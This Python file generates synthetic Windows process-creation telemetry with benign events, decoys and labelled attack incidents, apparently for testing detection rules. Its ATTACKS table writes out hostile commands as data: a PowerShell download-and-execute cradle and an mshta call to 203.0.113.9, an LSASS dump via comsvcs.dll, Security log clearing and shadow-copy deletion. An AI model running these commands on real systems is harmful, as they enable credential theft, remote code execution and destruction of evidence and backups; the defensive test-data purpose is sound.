"""One day of fictional Windows process-creation telemetry with planted attacks (labelled incidents) and benign look-alikes (decoys)."""
import random

HOSTS = [f"WS-{n:03d}" for n in range(1, 13)] + ["SRV-DB01", "SRV-FILE01", "SRV-APP02"]
USERS = ["alice", "bob", "carol", "dave", "erin", "frank", "grace", "heidi"]
OFFICE = "c:\\program files\\microsoft office\\root\\office16\\"
PS = "c:\\windows\\system32\\windowspowershell\\v1.0\\powershell.exe"
SYS = "c:\\windows\\system32\\"

BENIGN = [
    (SYS + "svchost.exe", "svchost.exe -k netsvcs -p", SYS + "services.exe"),
    ("c:\\program files\\google\\chrome\\application\\chrome.exe", "chrome.exe --type=renderer", "c:\\program files\\google\\chrome\\application\\chrome.exe"),
    (OFFICE + "winword.exe", "winword.exe /n report.docx", "c:\\windows\\explorer.exe"),
    (OFFICE + "excel.exe", "excel.exe budget.xlsx", "c:\\windows\\explorer.exe"),
    (SYS + "cmd.exe", "cmd.exe /c dir c:\\work", "c:\\windows\\explorer.exe"),
    (PS, "powershell.exe -File c:\\scripts\\inventory.ps1", "c:\\windows\\explorer.exe"),
    (SYS + "ipconfig.exe", "ipconfig /all", SYS + "cmd.exe"),
    (SYS + "rundll32.exe", "rundll32.exe printui.dll,PrintUIEntry /in /n\\\\print01\\floor2", "c:\\windows\\explorer.exe"),
    (SYS + "net.exe", "net use z: \\\\fs01\\share", SYS + "cmd.exe"),
    ("c:\\program files\\git\\bin\\git.exe", "git pull origin main", SYS + "cmd.exe"),
    (SYS + "reg.exe", "reg query hklm\\software\\microsoft\\windows\\currentversion\\uninstall", SYS + "cmd.exe"),
    (SYS + "wevtutil.exe", "wevtutil.exe qe System /c:5", SYS + "cmd.exe"),
]
CCM = "c:\\windows\\ccm\\ccmexec.exe"
DECOYS = [
    (PS, "powershell.exe -NoProfile -EncodedCommand SQBuAHYAZQBuAHQAbwByAHkA", CCM, "inventory agent runs encoded PowerShell"),
    (SYS + "schtasks.exe", "schtasks.exe /create /tn PatchWindow /tr c:\\windows\\ccm\\patch.exe /sc weekly", CCM, "patch tool creates scheduled tasks"),
    (SYS + "wevtutil.exe", "wevtutil.exe epl Security c:\\backup\\sec.evtx", "c:\\backup\\agent.exe", "backup exports (does not clear) the Security log"),
    ("c:\\tools\\procdump.exe", "procdump.exe -ma appserver.exe c:\\dumps\\app.dmp", SYS + "cmd.exe", "support engineer dumps an application, not LSASS"),
]
ATTACKS = {
    "T1204.002": [(SYS + "cmd.exe", "cmd.exe /c powershell -nop -w hidden -enc JABzAD0ATgBlAHcA", OFFICE + "winword.exe")],
    "T1059.001": [(PS, "powershell.exe -nop -w hidden -enc JABzAD0ATgBlAHcA", SYS + "cmd.exe"),
                  (PS, "powershell.exe IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')", SYS + "cmd.exe")],
    "T1003.001": [(SYS + "rundll32.exe", "rundll32.exe c:\\windows\\system32\\comsvcs.dll, MiniDump 612 c:\\users\\public\\l.dmp full", PS)],
    "T1070.001": [(SYS + "wevtutil.exe", "wevtutil.exe cl Security", SYS + "cmd.exe")],
    "T1218.005": [(SYS + "mshta.exe", "mshta.exe http://203.0.113.9/x.hta", OFFICE + "winword.exe")],
    "T1053.005": [(SYS + "schtasks.exe", "schtasks.exe /create /tn Updater /tr c:\\users\\public\\u.exe /sc minute", PS)],
    "T1490": [(SYS + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", SYS + "cmd.exe")],
}
INCIDENTS_PER_TECHNIQUE = 2


def generate(seed: int = 7) -> list[dict]:
    rnd = random.Random(seed)
    ev: list[dict] = []

    def add(host, user, t, image, cmd, parent, incident="", decoy=""):
        ev.append({"ts": t, "Computer": host, "User": user, "Image": image, "CommandLine": cmd, "ParentImage": parent,
                   "_incident": incident, "_decoy": decoy})

    for _ in range(520):
        image, cmd, parent = rnd.choice(BENIGN)
        add(rnd.choice(HOSTS), rnd.choice(USERS), rnd.randrange(86400), image, cmd, parent)
    for image, cmd, parent, why in DECOYS:
        for _ in range(4):
            add(rnd.choice(HOSTS), "svc-ops", rnd.randrange(86400), image, cmd, parent, decoy=why)
    for tech, steps in ATTACKS.items():
        for n in range(INCIDENTS_PER_TECHNIQUE):
            host, user, t0 = rnd.choice(HOSTS), rnd.choice(USERS), rnd.randrange(80000)
            for i, (image, cmd, parent) in enumerate(steps):
                add(host, user, t0 + i * 20, image, cmd, parent, incident=f"{tech}#{n + 1}")
    ev.sort(key=lambda e: e["ts"])
    for i, e in enumerate(ev):
        e["id"] = i
    return ev


EVENTS = generate()


def incident_ids(technique: str) -> set[str]:
    return {e["_incident"] for e in EVENTS if e["_incident"].startswith(technique + "#")}
